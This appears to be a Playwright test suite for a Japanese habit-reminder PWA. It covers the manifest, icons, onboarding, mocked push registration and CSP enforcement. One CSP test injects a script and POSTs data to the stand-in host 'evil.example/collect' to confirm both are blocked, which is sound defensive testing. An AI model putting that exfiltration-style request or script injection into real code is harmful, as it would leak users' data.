"""PWAの検証（ヘッドレスChrome）。localhost で app/ を配信し、PWAとして最低限成立しているかを見る。
iOS固有の挙動（ホーム画面追加・通知許可）はここでは確認できないため、実機手順は docs/roadmap.md を参照。
"""
import functools
from datetime import datetime
import json
import re
import struct
import threading
import zlib
import unittest
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from playwright.sync_api import sync_playwright

APP_DIR = Path(__file__).resolve().parent.parent / "app"
# 画面のテストは、文面を固定したセリフ集（2026-11-20 までの文）で動きを確かめる。文面を直してもテストを書き直さずに済むように。
# 本物のセリフ集（app/data/dialogue.json）は test_dialogue.py と、/real/ の下を開くテスト（話し方・アハウ）で確かめる
FIXTURE_DIALOGUE = Path(__file__).resolve().parent / "fixtures" / "dialogue_fixture.json"
MOOD_NORMAL = "localStorage.setItem('db.reports', JSON.stringify({ '2026-11-09': { mood: 'normal', done: '', left: '', tomorrow: '', savedAt: 1 } }));"  # 今日の調子を聞いたあと（D-073）
ADD_NONE = "#task-list .task-group[data-priority=none] .add-plus, #task-list .task-slot[data-priority=none] .add-slot"  # 優先度なしの「追加」（タスクがあれば見出しの ＋、なければ点線の欄。D-070）

# iPhone の 3 機種（V4-02）：(幅, 高さ), (上, 下のセーフエリア)
DEVICES = [((375, 667), (20, 0)), ((393, 852), (59, 34)), ((430, 932), (59, 34))]
# 裏に回す操作を模す（window.__vis を 'hidden' にして visibilitychange を発火する）
VISIBILITY = """
Object.defineProperty(Document.prototype, 'visibilityState', { configurable: true, get() { return window.__vis || 'visible'; } });
Object.defineProperty(Document.prototype, 'hidden', { configurable: true, get() { return (window.__vis || 'visible') === 'hidden'; } });
"""
# 初回だけの案内（D-261）は、案内のテスト（GUIDE_NEW を渡す）のほかでは出し終えたことにする
GUIDE_DONE = "try { if (!localStorage.getItem('db.guide')) localStorage.setItem('db.guide', JSON.stringify({ schedule: { done: true }, records: { done: true }, weekly: { done: true } })); } catch (_) {}"
GUIDE_FRESH = "if (!sessionStorage.getItem('guide')) { sessionStorage.setItem('guide', '1'); localStorage.setItem('db.guide', '{\"fresh\":true}'); }"  # これから使い始める人（D-269）
GUIDE_NEW = "if (!sessionStorage.getItem('guide')) { sessionStorage.setItem('guide', '1'); localStorage.setItem('db.guide', '{}'); }"
# 設定済み（ready）の状態を作る
READY = "localStorage.setItem('setup.done','1')"
# 予定画面のテスト用の予定（db.events の形。D-165）。前に画面に出していた仮の予定と同じ日・時刻
def _ev(i, date, title, start=None, end=None, end_date=None):
    if start:
        return {"id": "t%d" % i, "title": title, "allDay": False, "date": date, "start": start, "end": end}
    return {"id": "t%d" % i, "title": title, "allDay": True, "date": date, "endDate": end_date or date}
TEST_EVENTS = [_ev(1, "2026-11-03", "読書会", "19:00", "20:30"), _ev(2, "2026-11-12", "歯医者", "18:00", "18:30"),
               _ev(3, "2026-11-14", "部屋の片づけ"), _ev(4, "2026-11-14", "買い出し", "10:00", "11:00"),
               _ev(5, "2026-11-14", "友人と夕食", "19:00", "21:00"), _ev(6, "2026-11-18", "定期点検"),
               _ev(7, "2026-11-20", "旅行", end_date="2026-11-21"), _ev(8, "2026-11-26", "美容院", "15:00", "16:00"),
               _ev(9, "2026-11-28", "大掃除"), _ev(10, "2026-12-03", "読書会", "19:00", "20:30")]
# 読み込んでよいものの決まり（CSP。D-076 ③）に反したら、その画面の JS エラーとして数える（どのテストでも見張る）。
# テストで見た目を足すときは、style タグではなく CSSOM（setProperty・insertRule）を使う（CSP で止められるため）
CSP_GUARD = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', (e) => {
  window.__csp.push(e.violatedDirective + ' ' + e.blockedURI);
  throw new Error('CSP違反: ' + e.violatedDirective + ' ' + e.blockedURI);
});
"""
# 効果音（R8。D-139）：音の出口（AudioContext）を偽物にして、鳴らした音を window.__audio.starts に残す。
# 読み込んだ音は 2 秒分（1秒1000標本）で、先頭の標本にファイルのバイトの合計を入れる（どのファイルが鳴ったかを見分ける）。
# 0.1 秒のあとは無音（後ろの無音を切ると 0.099 秒＋余韻 0.02 秒＝119標本になる）
FAKE_AUDIO = """
window.__audio = { created: 0, starts: [], states: [] };
Object.defineProperty(navigator, 'audioSession', { configurable: true, value: { type: 'auto' } });
class FakeBuffer { constructor(ch, len, sr) { this.numberOfChannels = ch; this.length = len; this.sampleRate = sr; this.ch = [...Array(ch)].map(() => new Float32Array(len)); }
  getChannelData(c) { return this.ch[c]; } }
class FakeAudioContext {
  constructor() { __audio.created++; this.state = 'running'; this.currentTime = 0; this.destination = {}; }
  resume() { this.state = 'running'; __audio.states.push('resume'); return Promise.resolve(); }
  suspend() { this.state = 'suspended'; __audio.states.push('suspend'); return Promise.resolve(); }
  createBuffer(ch, len, sr) { return new FakeBuffer(ch, len, sr); }
  createDynamicsCompressor() { return { connect() {} }; }
  createGain() { return { gain: { value: 1 }, connect() {} }; }
  createBufferSource() {
    const s = { buffer: null, connect(g) { s.g = g; },
      start(t) { __audio.starts.push({ tag: s.buffer.getChannelData(0)[0], len: s.buffer.length, at: t, gain: s.g.gain.value, s99: s.buffer.getChannelData(0)[99] }); } };
    return s;
  }
  decodeAudioData(data) {
    const b = new FakeBuffer(1, 2000, 1000), d = b.getChannelData(0);
    d.fill(0.5, 1, 100);
    d[0] = new Uint8Array(data).reduce((a, x) => a + x, 0);
    return Promise.resolve(b);
  }
}
window.AudioContext = FakeAudioContext;
window.webkitAudioContext = FakeAudioContext;
"""
SOUND_TAGS = {sum(f.read_bytes()): f.stem for f in (APP_DIR / "sounds").glob("*.mp3")}
# ヘッドレスChromeは本物のプッシュ購読ができない（外部通信が必要）ため、購読処理だけ偽物にする
FAKE_PUSH = """
PushManager.prototype.getSubscription = async () => null;
PushManager.prototype.subscribe = async () => ({
  options: {},
  toJSON: () => ({ endpoint: 'https://web.push.apple.com/fake', keys: { p256dh: 'BBBB', auth: 'AAAA' } }),
});
"""


def make_png(w, h, rgba):
    """単色の PNG を作る（立ち絵の写真のテスト用）。rgba は (r, g, b, a)"""
    def chunk(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)
    raw = b"".join(b"\x00" + bytes(rgba) * w for _ in range(h))
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0)) + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b"")


class QuietHandler(SimpleHTTPRequestHandler):
    extensions_map = {**SimpleHTTPRequestHandler.extensions_map, ".webmanifest": "application/manifest+json"}

    # Playwright の wait_for_function は、待つあいだ画面の中で文字列を JS として評価する（eval）。CSP（D-076 ③）はそれを止めるので、
    # ふつうのテストでは eval だけを許して配り、CSP のほかの決まり（通信先・差し込みのスクリプト・style タグ）はそのまま効かせる。
    # /strict/ の下は、公開するものと同じ CSP のまま配る（CSP そのもののテスト用）
    def do_GET(self):
        if self.path.startswith("/strict/"):
            self.path = self.path[len("/strict"):]
            return super().do_GET()
        real = self.path.startswith("/real/")  # 本物のセリフ集で開く
        if real:
            self.path = self.path[len("/real"):]
        name = self.path.split("?")[0].split("#")[0]
        if name == "/data/dialogue.json" and not real:
            body = FIXTURE_DIALOGUE.read_bytes()
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return None
        if name in ("/index.html", "/send.html"):
            body = (APP_DIR / name[1:]).read_bytes().replace(b"script-src 'self';", b"script-src 'self' 'unsafe-eval';", 1)
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return None
        return super().do_GET()

    def log_message(self, *a):
        pass


class PwaTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        handler = functools.partial(QuietHandler, directory=str(APP_DIR))
        # 1人ずつしか応対しない HTTPServer だと、ブラウザが先に開いて何も送らない接続があるとき、次の読み込みが止まる
        cls.server = ThreadingHTTPServer(("127.0.0.1", 0), handler)
        threading.Thread(target=cls.server.serve_forever, daemon=True).start()
        cls.base = f"http://127.0.0.1:{cls.server.server_port}/"
        cls.pw = sync_playwright().start()
        cls.browser = cls.pw.chromium.launch(
            executable_path="/usr/bin/google-chrome",
        )
        new_context = cls.browser.new_context

        def guarded_context(*a, **k):
            ctx = new_context(*a, **k)
            ctx.add_init_script(CSP_GUARD)
            ctx.add_init_script(GUIDE_DONE)
            return ctx

        cls.browser.new_context = guarded_context

    @classmethod
    def tearDownClass(cls):
        cls.browser.close()
        cls.pw.stop()
        cls.server.shutdown()

    def new_page(self, permissions=None, init_script=None):
        ctx = self.browser.new_context(permissions=permissions or [])
        if init_script:
            ctx.add_init_script(init_script)
        self.addCleanup(ctx.close)
        page = ctx.new_page()
        errors = []
        page.on("pageerror", lambda e: errors.append(str(e)))
        self.addCleanup(lambda: self.assertEqual(errors, [], "JSエラーが出ている"))
        return page

    def test_manifest_is_installable_shape(self):
        m = json.loads((APP_DIR / "manifest.webmanifest").read_text(encoding="utf-8"))
        self.assertEqual(m["display"], "standalone")
        sizes = {i["sizes"] for i in m["icons"]}
        self.assertTrue({"192x192", "512x512"} <= sizes)
        for icon in m["icons"]:
            self.assertTrue((APP_DIR / icon["src"]).exists(), icon["src"])

    def test_name_under_the_icon_is_the_same_everywhere(self):
        """ホーム画面のアイコンの下の名前（D-238・D-245）。通知の「from ◯◯」にも出る：iPhone 用の指定・題名・マニフェストで同じ。省略されない長さで、アプリの名前の一部"""
        html = (APP_DIR / "index.html").read_text(encoding="utf-8")
        m = json.loads((APP_DIR / "manifest.webmanifest").read_text(encoding="utf-8"))
        names = [re.search(r'<title>(.*?)</title>', html)[1], re.search(r'name="apple-mobile-web-app-title" content="(.*?)"', html)[1], m["short_name"]]
        self.assertEqual(names, ["キィニチ"] * 3)
        self.assertLessEqual(len(m["short_name"]), 7)
        self.assertIn(m["short_name"], m["name"])
        title = re.search(r"const TITLE = '(.*?)'", (APP_DIR / "notice.js").read_text(encoding="utf-8"))[1]  # 通知の題名・最初の画面・招待の案内は、アプリの名前と同じ
        self.assertEqual([m["name"], title, re.search(r"<h1>(.*?)<small>非公式", html)[1]], ["いちにちキィニチ"] * 3)
        self.assertIn(f"'{title}の招待コードです。'", (APP_DIR / "app.js").read_text(encoding="utf-8"))
        self.assertIn(f"const NOTICE_TITLE = '{title}';", (APP_DIR.parent / "worker" / "worker_v2.js").read_text(encoding="utf-8"))

    def test_every_icon_setting_uses_the_same_drawing(self):
        """アプリのアイコン（D-227）：iPhone のホーム画面・マニフェスト・通知・キャッシュのどれも、利用者の64マスの絵から作った新しい画像を指す"""
        html = (APP_DIR / "index.html").read_text(encoding="utf-8")
        touch = re.findall(r'<link rel="apple-touch-icon" sizes="(\d+)x\1" href="([^"]+)">', html)
        self.assertEqual(touch, [("120", "icons/kinich-120.png"), ("180", "icons/kinich-180.png")])
        self.assertEqual(html.count('rel="apple-touch-icon"'), 2)
        manifest = [(i["sizes"].split("x")[0], i["src"]) for i in json.loads((APP_DIR / "manifest.webmanifest").read_text(encoding="utf-8"))["icons"]]
        self.assertEqual(manifest, [("192", "icons/kinich-192.png"), ("512", "icons/kinich-512.png")])
        sw = (APP_DIR / "sw.js").read_text(encoding="utf-8")
        self.assertIn("icon: 'icons/kinich-192.png'", sw)
        for size, src in touch + manifest:
            self.assertIn(f"'./{src}'", sw)
            head = (APP_DIR / src).read_bytes()[:26]
            self.assertEqual((int.from_bytes(head[16:20], "big"), int.from_bytes(head[20:24], "big")), (int(size), int(size)), src)
            self.assertIn(head[25], (2, 3), src)  # 透明な所がない（iPhone は透明を黒く塗る）
        for name in ("index.html", "manifest.webmanifest", "sw.js"):
            self.assertNotIn("icons/icon-", (APP_DIR / name).read_text(encoding="utf-8"), name)  # 前のアイコンはどこからも使わない

    def test_page_loads_and_service_worker_registers(self):
        page = self.new_page()
        page.goto(self.base + "index.html")
        page.wait_for_selector("#sw-status.ok", state="attached", timeout=10_000)
        self.assertEqual(page.text_content("#sw-status"), "登録済み")
        self.assertEqual(page.text_content("#source"), "URLを直接開いた")
        # 画面の版と sw.js のキャッシュ版が一致している（更新し忘れ防止）
        sw = (APP_DIR / "sw.js").read_text(encoding="utf-8")
        self.assertIn(f"const CACHE_VERSION = '{page.text_content('#app-version')}'", sw)

    def test_csp_is_strict_and_every_screen_loads_without_violations(self):
        """CSP（D-076 ③）：スクリプトはこのサイトのファイルだけ。どの画面を開いても違反が出ない（違反は CSP_GUARD が JS エラーにする）"""
        index = (APP_DIR / "index.html").read_text(encoding="utf-8")
        send = (APP_DIR / "send.html").read_text(encoding="utf-8")
        for html in (index, send):
            csp = re.search(r'http-equiv="Content-Security-Policy" content="([^"]+)"', html).group(1)
            self.assertIn("script-src 'self';", csp)
            self.assertIn("object-src 'none'", csp)
            self.assertIn("base-uri 'none'", csp)
            self.assertNotIn("unsafe-eval", csp)
            self.assertNotIn("connect-src *", csp)
        index_csp = re.search(r'http-equiv="Content-Security-Policy" content="([^"]+)"', index).group(1)
        self.assertNotIn("unsafe-inline", index_csp)
        self.assertNotIn("<script>", index)
        self.assertNotIn(' style="', index)
        page = self.new_page(permissions=["notifications"], init_script=READY)
        page.goto(self.base + "strict/index.html?mode=standalone")  # 公開するものと同じ CSP
        page.wait_for_selector("#sw-status.ok", state="attached", timeout=10_000)
        for view in ["tasks", "report", "timer", "schedule", "settings", "system", "home"]:
            page.evaluate("(v) => { location.hash = '#' + v; }", view)
            page.wait_for_selector(f"#view-{view}", state="visible", timeout=3_000)
        self.assertEqual(page.evaluate("window.__csp"), [])
        page2 = self.new_page()
        page2.goto(self.base + "strict/send.html")
        page2.wait_for_selector("#send-status", state="attached")
        self.assertNotEqual(page2.input_value("#click"), "")
        self.assertEqual(page2.evaluate("window.__csp"), [])

    def test_csp_blocks_injected_script_and_unknown_hosts(self):
        """CSP が効いている：差し込まれたスクリプトは動かず、決めていない送り先には通信しない"""
        ctx = self.browser.new_context()
        self.addCleanup(ctx.close)
        page = ctx.new_page()
        page.goto(self.base + "strict/index.html")
        page.wait_for_selector("#sw-status.ok", state="attached", timeout=10_000)
        ran = page.evaluate("""() => new Promise((resolve) => {
          const s = document.createElement('script');
          s.textContent = 'window.__injected = 1';
          document.body.append(s);
          setTimeout(() => resolve(window.__injected === 1), 50);
        })""")
        self.assertFalse(ran)
        blocked = page.evaluate("() => fetch('https://evil.example/collect', { method: 'POST', body: 'x' }).then(() => false, () => true)")
        self.assertTrue(blocked)
        violations = page.evaluate("window.__csp")
        self.assertTrue(any(v.startswith("script-src") for v in violations), violations)
        self.assertTrue(any(v.startswith("connect-src") for v in violations), violations)

    def test_opened_from_notification_is_detected(self):
        page = self.new_page()
        page.goto(self.base + "index.html?source=ntfy")
        self.assertEqual(page.text_content("#source"), "通知（ntfy）のタップ")

    def test_send_page_posts_scheduled_notification_to_ntfy(self):
        page = self.new_page()
        sent = []

        def fake_ntfy(route):
            sent.append(route.request)
            route.fulfill(status=200, content_type="application/json",
                          headers={"Access-Control-Allow-Origin": "*"},
                          body='{"id":"fake","time":1800000000}')

        page.route("https://ntfy.sh/", fake_ntfy)
        page.goto(self.base + "send.html")
        self.assertTrue(page.input_value("#click").endswith("/index.html?source=ntfy"))
        page.click("#send")  # トピック未入力
        self.assertIn("トピック名を入力", page.text_content("#send-status"))
        page.fill("#topic", "test-topic")
        page.select_option("#delay", "5")
        page.click("#send")
        page.wait_for_selector("#send-status.ok", timeout=5_000)
        self.assertEqual(len(sent), 1)
        body = json.loads(sent[0].post_data)
        self.assertEqual(body["topic"], "test-topic")
        self.assertTrue(body["delay"].isdigit())
        self.assertIn("予定", body["message"])
        # application/json を付けるとCORSの事前確認が必要になるため、付けていないことを確認
        self.assertNotIn("json", sent[0].headers.get("content-type", ""))

    def test_generated_topic_is_random_and_remembered(self):
        page = self.new_page()
        page.goto(self.base + "send.html")
        page.click("#gen-topic")
        t1 = page.input_value("#topic")
        self.assertRegex(t1, r"^kiinichi-[0-9a-f]{24}$")
        page.reload()
        self.assertEqual(page.input_value("#topic"), t1)

    def test_send_page_has_only_ntfy(self):
        """検証用の送信ページは ntfy だけ（Web Push の欄は前の送信サーバーの /api/send を使っていたので外した。D-185）"""
        page = self.new_page()
        page.goto(self.base + "send.html")
        self.assertTrue(page.is_visible("#send"))
        self.assertEqual(page.locator("#wp-send, #wp-token, #wp-worker-url").count(), 0)
        html = (APP_DIR / "send.html").read_text(encoding="utf-8")
        self.assertNotIn("workers.dev", html)

    def test_safari_shows_only_add_to_home_screen_guide(self):
        page = self.new_page()
        page.goto(self.base + "index.html")
        self.assertEqual(page.get_attribute("body", "data-state"), "safari")
        self.assertTrue(page.is_visible("#onboard-safari"))
        self.assertFalse(page.is_visible("#main"))
        self.assertFalse(page.is_visible("#onboard-setup"))

    def setup_page(self, init_script=""):
        """初期設定の画面と、2つの送信サーバーの偽物（呼ばれた内容を calls に残す）"""
        page = self.new_page(permissions=["notifications"], init_script=FAKE_PUSH + init_script)
        calls = []

        def fake_worker(route):
            req = route.request
            calls.append(req)
            cors = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "Authorization, Content-Type",
                    "Access-Control-Allow-Methods": "GET, POST, OPTIONS"}
            if req.method == "OPTIONS":
                route.fulfill(status=204, headers=cors)
            elif req.url.endswith("/api/vapid-public-key"):
                route.fulfill(status=200, content_type="application/json", headers=cors,
                              body='{"publicKey":"BHwerwZnkkro38y8e_YA6eiURgYes1c4BxSzHrU8kWsGJcOF7AvYnH2mievzMzSHhWWTG2DdGjnPDcDXpwrbsYM"}')
            elif req.url.endswith("/api/register"):
                p = json.loads(req.post_data)
                if p["invite"] != "ABCD-EFGH-JKLM":
                    route.fulfill(status=403, content_type="application/json", headers=cors, body='{"error":"この招待コードは使えません。入力の間違いか、期限切れか、使用済みです","code":"bad_invite"}')
                else:
                    route.fulfill(status=200, content_type="application/json", headers=cors, body=json.dumps({"ok": True, "id": p["id"], "role": "member", "weekly": False}))
            else:
                route.fulfill(status=200, content_type="application/json", headers=cors, body='{"ok":true}')

        page.route("https://kiinichi-push-v2.numwm.workers.dev/**", fake_worker)
        for url, handler in self.REAL_LINES.items():
            page.route(url, handler)
        page.goto(self.base + "index.html?mode=standalone")
        page.wait_for_function("dialogue !== null")
        self.assertEqual(page.get_attribute("body", "data-state"), "setup")
        self.assertFalse(page.is_visible("#main"))
        page.wait_for_selector("#sw-status.ok", state="attached", timeout=10_000)
        return page, calls

    def setup_next(self, page, now=None):
        """初期設定の「次へ」を押し、次の画面が出るまで待つ。now は次の画面の名前"""
        page.click("#setup-start")
        if now:
            page.wait_for_function("(n) => document.getElementById('onboard-setup').dataset.page === n", arg=now, timeout=5_000)

    def setup_to_level(self, page):
        """話し方と招待コードを済ませて、声掛けの量の画面まで進む"""
        self.setup_next(page, "code")
        page.fill("#setup-invite", "ABCD-EFGH-JKLM")
        self.setup_next(page, "level")

    def setup_time(self, page, item):
        return page.text_content(f"#onboard-setup [data-time={item}] .setup-time span")

    def test_first_launch_setup_with_invite_registers_device(self):
        """友人の初期設定（D-173・D-225）：話し方 → 招待コードで登録 → 声掛けの量 → 時刻 → 許可 → 購読。鍵は端末にだけ置く"""
        page, calls = self.setup_page()
        self.setup_next(page, "code")
        # 何も入れずに押す → 招待コードを促し、進まない
        page.click("#setup-start")
        self.assertEqual(page.text_content("#setup-status"), "招待コードを入力してください")
        self.assertEqual(calls, [])
        # 違う招待コード → 送信サーバーの理由を出し、登録しない
        page.fill("#setup-invite", "WRONG")
        page.click("#setup-start")
        page.wait_for_function("document.getElementById('setup-status').textContent.includes('この招待コードは使えません')", timeout=5_000)
        self.assertEqual(page.get_attribute("#onboard-setup", "data-page"), "code")
        self.assertIsNone(page.evaluate("localStorage.getItem('push.device')"))
        # 正しい招待コード → この画面で登録まで済ませる。戻っても、もう一度は使わない
        page.fill("#setup-invite", "ABCD-EFGH-JKLM")
        self.setup_next(page, "level")
        registers = lambda: [c for c in calls if c.method == "POST" and c.url.endswith("/api/register")]
        self.assertEqual(len(registers()), 2)
        page.click("#setup-back")
        self.assertTrue(page.evaluate("document.getElementById('setup-invite').readOnly"))
        self.setup_next(page, "level")
        self.assertEqual(len(registers()), 2)
        self.assertEqual(page.get_attribute("body", "data-state"), "setup")
        for now in ("sleep", "day", "meal", "vary"):
            self.setup_next(page, now)
        page.click("#setup-start")
        page.wait_for_function("document.body.dataset.state === 'ready'", timeout=10_000)
        reg = registers()[-1]
        self.assertTrue(reg.url.startswith("https://kiinichi-push-v2.numwm.workers.dev/"))
        p = json.loads(reg.post_data)
        self.assertRegex(p["id"], r"^[A-Za-z0-9_-]{22}$")
        self.assertRegex(p["secret"], r"^[A-Za-z0-9_-]{43}$")
        self.assertNotIn("authorization", reg.headers)
        dev = json.loads(page.evaluate("localStorage.getItem('push.device')"))
        self.assertEqual((dev["id"], dev["secret"], dev["role"], dev["weekly"]), (p["id"], p["secret"], "member", False))
        sub = [c for c in calls if c.method == "POST" and c.url.endswith("/api/subscribe")][0]
        self.assertTrue(sub.url.startswith("https://kiinichi-push-v2.numwm.workers.dev/"))
        self.assertEqual(sub.headers["authorization"], f"Bearer {p['id']}.{p['secret']}")
        self.assertFalse(any("kiinichi-push.numwm" in c.url for c in calls), "前の送信サーバーは呼ばない")
        # 通知とデータの通知の設定：この端末・解除と作り直しのボタン。管理者向けは出ない
        page.goto(self.base + "index.html?mode=standalone#system")
        self.assertEqual(page.get_attribute("body", "data-state"), "ready")
        self.assertIn(p["id"][:6], page.text_content("#push-device"))
        self.assertNotIn("週報", page.text_content("#push-device"))  # 種類は出さない（D-176）
        self.assertTrue(page.is_visible("#push-unregister") and page.is_visible("#push-rotate"))
        self.assertFalse(page.is_visible("#push-join") or page.is_visible("#owner-card"))

    def test_setup_asks_times_and_saves_at_the_end(self):
        """時刻（D-225）：−と＋は1時間ずつ、数字を押すと直接入れられる。起床を動かすと朝食は30分後についてくる（朝食を自分で動かすまで）。
        間が短すぎれば進まない。最後に押すまで保存しない。学校なら読み直して名前が変わり、ホームの一言も出る"""
        page, calls = self.setup_page()
        self.setup_to_level(page)
        page.click("#setup-level [data-level=high]")
        self.setup_next(page, "sleep")
        self.assertEqual((self.setup_time(page, "wake"), self.setup_time(page, "sleep")), ("6:30", "23:00"))
        page.fill("[data-time=wake] input", "23:30")
        page.click("#setup-start")
        self.assertIn("1〜16時間にしてください", page.text_content("#setup-status"))
        self.assertEqual(page.get_attribute("#onboard-setup", "data-page"), "sleep")
        page.fill("[data-time=wake] input", "06:45")
        self.assertEqual(page.text_content("#setup-status"), "")
        page.click("[data-time=wake] button[aria-label='起床を1時間遅く']")
        page.click("[data-time=sleep] button[aria-label='就寝を1時間遅く']")
        page.fill("[data-time=sleep] input", "")  # 空にしたら変えない
        self.assertEqual((self.setup_time(page, "wake"), self.setup_time(page, "sleep")), ("7:45", "0:00"))
        self.setup_next(page, "day")
        self.assertEqual((self.setup_time(page, "work_start"), self.setup_time(page, "work_end")), ("9:00", "18:00"))
        page.click("#setup-daytime [data-daytime=none]")
        self.assertTrue(page.is_hidden("#setup-work"))
        page.click("#setup-daytime [data-daytime=school]")
        self.assertEqual((self.setup_time(page, "work_start"), self.setup_time(page, "work_end")), ("8:30", "15:30"))
        page.click("[data-time=work_end] button[aria-label='終わりを1時間早く']")
        self.setup_next(page, "meal")
        self.assertEqual(self.setup_time(page, "breakfast"), "8:15")
        page.click("[data-time=breakfast] button[aria-label='朝食を1時間早く']")
        page.fill("[data-time=bath] input", "20:15")
        page.click("#setup-back"); page.click("#setup-back")
        page.click("[data-time=wake] button[aria-label='起床を1時間早く']")
        self.setup_next(page, "day")
        self.setup_next(page, "meal")
        self.assertEqual(self.setup_time(page, "breakfast"), "7:15")  # 自分で動かしたので、もうついてこない
        self.setup_next(page, "vary")
        self.assertIsNone(page.evaluate("localStorage.getItem('db.routine')"))
        page.evaluate("navigator.serviceWorker.getRegistrations().then((rs) => Promise.all(rs.map((r) => r.unregister())))")  # 読み直しのあとも、本物のセリフ集を読ませる
        with page.expect_navigation(timeout=10_000):
            page.click("#setup-start")
        page.wait_for_function("document.body.dataset.state === 'ready' && dialogue !== null", timeout=10_000)
        r = json.loads(page.evaluate("localStorage.getItem('db.routine')"))
        self.assertEqual(r["weekday"]["sleep"], {"start": "00:00", "min": 405})
        self.assertEqual([r["weekday"][k]["start"] for k in ("breakfast", "lunch", "dinner", "bath")], ["07:15", "12:00", "19:00", "20:15"])
        self.assertEqual(r["weekday"]["work"], {"start": "08:30", "min": 360})
        self.assertIsNone(r["holiday"]["work"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["daytime"], "school")
        self.assertEqual(page.evaluate("ROUTINE_ITEMS.find(([id]) => id === 'work_start')[1]"), "授業開始")
        page.wait_for_function("kinichOnly(candidates('setup.done')[0]) === document.getElementById('bubble-text').textContent", timeout=3_000)
        # 毎日の時刻を保存済みなら、もう一度の初期設定では時刻を聞かず、上書きしない（登録も済んでいるので招待コードも聞かない）
        page.evaluate("localStorage.removeItem('setup.done'); localStorage.removeItem('push.device')")
        page.reload()
        self.assertEqual(page.get_attribute("body", "data-state"), "setup")
        self.assertEqual(page.evaluate("Setup.flow()"), ["tone", "code", "level"])

    def test_setup_line_and_pages_follow_level(self):
        """量ごとの違い（D-225）：「ひかえめ」は食事を聞かない。「しっかり」は日中の時刻と入浴も聞く。光る印と説明が選んだ量に合い、一言は選んだ話し方で出る"""
        page, calls = self.setup_page()
        said = lambda key: self.assertEqual(page.text_content("#setup-line"), page.evaluate("(k) => kinichOnly(candidates(k)[0])", key), key)
        lamps = lambda: page.eval_on_selector_all("#setup-lamps li.on", "els => els.map((e) => e.textContent).join('・')")
        said("first_launch.default")
        page.click("#setup-tone [data-tone=friend]")
        self.assertEqual(page.evaluate("Prefs.get('tone')"), "friend")
        said("first_launch.default")
        self.setup_next(page, "code")
        said("setup.code")
        page.fill("#setup-invite", "ABCD-EFGH-JKLM")
        page.press("#setup-invite", "Enter")
        page.wait_for_function("document.getElementById('onboard-setup').dataset.page === 'level'", timeout=5_000)
        said("setup.level")
        self.assertEqual(page.text_content("#setup-level [aria-pressed=true]"), "ふつう")
        want = {"low": ("起床・就寝", "起床と就寝の時刻になったら声をかけます。", ["tone", "code", "level", "sleep", "day", "vary"]),
                "normal": ("起床・朝食・昼食・夕食・就寝", "起床と就寝は、時刻になったら声をかけます。食事は、30分過ぎても記録がなければ声をかけます。", ["tone", "code", "level", "sleep", "day", "meal", "vary"]),
                "high": ("起床・朝食・始業・昼食・終業・夕食・入浴・就寝", "「ふつう」に加えて、始業・終業・入浴も時刻になったら声をかけます。", ["tone", "code", "level", "sleep", "day", "meal", "vary"])}
        for level, (on, note, flow) in want.items():
            page.click(f"#setup-level [data-level={level}]")
            self.assertEqual((lamps(), page.text_content("#setup-level-note"), page.evaluate("Setup.flow()")), (on, note, flow))
            self.assertEqual(page.locator("#setup-steps i").count(), len(flow))
        self.setup_next(page, "sleep"); said("setup.sleep")
        self.setup_next(page, "day"); said("setup.day_time")
        page.click("#setup-daytime [data-daytime=none]")
        self.setup_next(page, "meal"); said("setup.meal_bath")
        self.assertTrue(page.is_visible("[data-time=bath]"))
        for _ in range(3):
            page.click("#setup-back")
        self.assertEqual((lamps(), page.text_content("#setup-level-note")), ("起床・朝食・昼食・夕食・入浴・就寝", "「ふつう」に加えて、入浴も時刻になったら声をかけます。"))
        page.click("#setup-level [data-level=normal]")
        self.setup_next(page, "sleep")
        self.setup_next(page, "day"); said("setup.day")
        self.assertTrue(page.is_hidden("#setup-work"))
        self.assertEqual(page.text_content("#setup-start"), "次へ")
        self.setup_next(page, "meal"); said("setup.meal")
        self.assertTrue(page.is_hidden("[data-time=bath]"))
        self.assertEqual(page.text_content("#setup-start"), "次へ")
        self.setup_next(page, "vary"); said("setup.vary")
        page.click("#setup-vary [data-vary=yes]")
        self.setup_next(page, "types"); said("setup.types")
        self.assertEqual(page.locator("#setup-steps i").count(), 8)
        self.assertEqual((page.text_content("#setup-start"), page.text_content("#setup-status")), ("通知をオンにして始める", "次に出る確認で「許可」を押してください"))

    def test_setup_can_start_without_notifications(self):
        """通知を断っても始められる（D-225）。ホームに通知の印は出さず、送信サーバーに予約も入れない。タイマーには届かない理由を出し、確認をもう一度勝手に出さない"""
        page, calls = self.setup_page(init_script="""(() => { let st = sessionStorage.getItem('perm') || 'default'; window.__asked = 0;
          Object.defineProperty(Notification, 'permission', { get: () => st, configurable: true });
          Notification.requestPermission = () => { window.__asked++; st = 'denied'; sessionStorage.setItem('perm', st); return Promise.resolve(st); }; })();""")
        self.setup_to_level(page)
        page.click("#setup-level [data-level=low]")
        self.setup_next(page, "sleep")
        self.setup_next(page, "day")
        self.setup_next(page, "vary")
        self.assertEqual(page.text_content("#setup-start"), "通知をオンにして始める")
        page.click("#setup-start")
        page.wait_for_function("document.body.dataset.state === 'ready'", timeout=10_000)
        self.assertEqual(page.evaluate("[window.__asked, Prefs.callLevel(), localStorage.getItem('setup.done')]"), [1, "low", "1"])
        self.assertTrue(json.loads(page.evaluate("localStorage.getItem('db.guide')"))["fresh"])  # 初めての人にだけ出す案内の印（D-269）
        self.assertEqual(self.bubble(page), page.evaluate("kinichOnly(candidates('setup.done')[0])"))
        self.assertTrue(page.is_hidden("#push-alert"))
        page.evaluate("Voice.sync(); location.hash = '#timer'")
        page.click("#timer-list li[data-id=work] .task-main")
        page.wait_for_function("document.getElementById('timer-notify').textContent.includes('通知がオフです')", timeout=5_000)
        page.wait_for_timeout(300)
